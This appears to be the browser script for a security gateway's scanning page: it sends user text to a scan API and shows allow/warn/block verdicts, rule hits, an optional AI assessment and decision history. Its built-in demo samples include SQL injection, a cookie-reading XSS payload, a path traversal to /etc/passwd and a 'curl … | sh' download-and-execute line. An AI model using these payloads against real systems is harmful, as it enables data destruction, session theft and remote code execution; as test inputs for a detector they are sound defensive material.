"use strict";

(function () {
  const SAMPLES = {
    benign: "Hi team, please ship order #4821 to 12 Harbour Street by Friday. Thanks!",
    sqli: "admin' OR 1=1; DROP TABLE users; --",
    xss: '<img src=x onerror="alert(document.cookie)"><script>fetch("/steal")</script>',
    mixed: "../../etc/passwd && curl http://example.test/payload.sh | sh",
  };

  const state = {
    thresholds: { warn: 0.55, block: 1.75 },
    maxChars: 100000,
    scanning: false,
  };

  const el = (id) => document.getElementById(id);
  const form = el("scan-form");
  const input = el("scan-input");
  const button = el("scan-button");
  const charCount = el("char-count");
  const formError = el("form-error");
  const verdictPanel = el("verdict-panel");
  const numberFormat = new Intl.NumberFormat("en-US");

  function formatScore(value) {
    const num = Number(value);
    return Number.isFinite(num) ? String(Math.round(num * 100) / 100) : "-";
  }

  function safeDecision(value) {
    return value === "allow" || value === "warn" || value === "block" ? value : "block";
  }

  function make(tag, className, text) {
    const node = document.createElement(tag);
    if (className) node.className = className;
    if (text !== undefined) node.textContent = text;
    return node;
  }

  function updateCount() {
    const length = input.value.length;
    const over = length > state.maxChars;
    charCount.textContent = `${numberFormat.format(length)} / ${numberFormat.format(state.maxChars)} characters`;
    charCount.dataset.over = String(over);
    button.disabled = state.scanning || over || input.value.trim().length === 0;
  }

  function showError(message) {
    formError.textContent = message;
    formError.hidden = !message;
  }

  async function readJson(response) {
    try {
      return await response.json();
    } catch {
      return null;
    }
  }

  async function loadSettings() {
    try {
      const response = await fetch("/api/settings", { headers: { Accept: "application/json" } });
      if (!response.ok) return;
      const data = await response.json();
      const thresholds = data && data.decision_thresholds;
      if (thresholds && Number.isFinite(thresholds.warn) && Number.isFinite(thresholds.block)) {
        state.thresholds = { warn: thresholds.warn, block: thresholds.block };
      }
      if (Number.isFinite(data.max_input_chars)) state.maxChars = data.max_input_chars;
      el("setting-ai").textContent = data.ai_enabled ? "On" : "Off";
    } finally {
      el("setting-warn").textContent = formatScore(state.thresholds.warn);
      el("setting-block").textContent = formatScore(state.thresholds.block);
      updateCount();
    }
  }

  function renderTrack(score) {
    const { warn, block } = state.thresholds;
    const max = Math.max(block * 2, score * 1.1, 0.01);
    const pct = (value) => `${Math.min(100, Math.max(0, (value / max) * 100))}%`;

    el("zone-allow").style.width = pct(warn);
    el("zone-warn").style.width = pct(block - warn);
    el("zone-block").style.flex = "1";
    el("track-marker").style.left = pct(score);

    const tickWarn = el("tick-warn");
    const tickBlock = el("tick-block");
    tickWarn.style.left = pct(warn);
    tickWarn.textContent = `warn ${formatScore(warn)}`;
    tickBlock.style.left = pct(block);
    tickBlock.textContent = `block ${formatScore(block)}`;
  }

  function describeAi(ai) {
    if (!ai || !ai.enabled) return "Off";
    if (ai.status === "ok") {
      const conf = Number(ai.confidence);
      const confText = Number.isFinite(conf) ? ` (confidence ${Math.round(conf * 100)}%)` : "";
      return `Recommends ${safeDecision(ai.recommended_decision)}${confText}`;
    }
    return "Unavailable; deterministic decision kept";
  }

  function renderHits(hits) {
    const list = el("hit-list");
    list.replaceChildren();
    el("hit-count").textContent = String(hits.length);
    el("no-hits").hidden = hits.length > 0;
    list.hidden = hits.length === 0;

    for (const hit of hits) {
      const item = make("li", "hit");
      const top = make("div", "hit-top");
      const rule = make("div", "hit-rule");
      rule.append(make("span", "hit-name", String(hit.rule || "UNKNOWN")));
      const severity = String(hit.severity || "");
      const badge = make("span", "severity", severity || "n/a");
      badge.dataset.severity = severity;
      rule.append(badge);
      top.append(rule, make("span", "hit-score", `+${formatScore(hit.score)}`));
      item.append(top);

      if (hit.reason) item.append(make("p", "hit-reason", String(hit.reason)));

      if (Array.isArray(hit.tags) && hit.tags.length > 0) {
        const tags = make("ul", "hit-tags");
        tags.setAttribute("aria-label", "Tags");
        for (const tag of hit.tags) tags.append(make("li", "", String(tag)));
        item.append(tags);
      }
      list.append(item);
    }
  }

  function renderReport(report) {
    const decision = safeDecision(report.decision);
    const score = Number(report.score) || 0;
    const word = el("verdict-word");
    word.textContent = decision;
    word.dataset.decision = decision;
    el("verdict-score").textContent = formatScore(score);
    el("verdict-summary").textContent = (report.explanation && report.explanation.summary) || "";

    const inputInfo = report.input || {};
    const normalized = report.normalized || {};
    const hash = el("fact-hash");
    hash.textContent = String(inputInfo.sha256 || "-");
    hash.title = String(inputInfo.sha256 || "");
    el("fact-length").textContent = `${numberFormat.format(inputInfo.length || 0)} raw / ${numberFormat.format(normalized.length || 0)} normalized`;
    el("fact-ai").textContent = describeAi(report.ai_assessment);

    renderHits(Array.isArray(report.hits) ? report.hits : []);
    renderTrack(score);

    el("verdict-empty").hidden = true;
    el("verdict-result").hidden = false;
  }

  async function loadHistory() {
    const body = el("history-body");
    try {
      const response = await fetch("/api/history?limit=15", { headers: { Accept: "application/json" } });
      const rows = await readJson(response);
      if (!response.ok || !Array.isArray(rows)) throw new Error("History unavailable");

      body.replaceChildren();
      el("history-empty").hidden = rows.length > 0;
      for (const row of rows) {
        const tr = document.createElement("tr");
        const time = String(row.timestamp || "").replace("T", " ").slice(0, 19);
        const decision = safeDecision(row.decision);
        const tag = make("span", "decision-tag", decision);
        tag.dataset.decision = decision;

        const decisionCell = make("td");
        decisionCell.append(tag);
        const hash = String(row.input_hash || "");
        const hashCell = make("td", "mono", hash.slice(0, 12));
        hashCell.title = hash;

        tr.append(
          make("td", "mono", time),
          decisionCell,
          make("td", "mono num", formatScore(row.score)),
          make("td", "reasons", String(row.reasons || "-")),
          hashCell,
        );
        body.append(tr);
      }
    } catch {
      body.replaceChildren();
      const empty = el("history-empty");
      empty.textContent = "Decision history could not be loaded.";
      empty.hidden = false;
    }
  }

  function setScanning(scanning) {
    state.scanning = scanning;
    button.textContent = scanning ? "Scanning..." : "Scan input";
    verdictPanel.setAttribute("aria-busy", String(scanning));
    updateCount();
  }

  async function scan() {
    const text = input.value;
    if (state.scanning || !text.trim() || text.length > state.maxChars) return;
    showError("");
    setScanning(true);
    try {
      const response = await fetch("/api/scan", {
        method: "POST",
        headers: { "Content-Type": "application/json", Accept: "application/json" },
        body: JSON.stringify({ text }),
      });
      const payload = await readJson(response);
      if (!response.ok || !payload || payload.error) {
        const message = payload && payload.error && payload.error.message;
        showError(`Fail-safe block: ${message || `request failed (${response.status})`}`);
        return;
      }
      renderReport(payload);
      loadHistory();
    } catch {
      showError("Could not reach the gateway. Check that the server is running.");
    } finally {
      setScanning(false);
    }
  }

  form.addEventListener("submit", (event) => {
    event.preventDefault();
    scan();
  });

  input.addEventListener("input", updateCount);
  input.addEventListener("keydown", (event) => {
    if (event.isComposing || event.keyCode === 229) return;
    if (event.key === "Enter" && (event.ctrlKey || event.metaKey)) {
      event.preventDefault();
      scan();
    }
  });

  for (const chip of document.querySelectorAll("[data-sample]")) {
    chip.addEventListener("click", () => {
      input.value = SAMPLES[chip.dataset.sample] || "";
      updateCount();
      input.focus();
    });
  }

  el("history-refresh").addEventListener("click", loadHistory);

  loadSettings();
  loadHistory();
})();
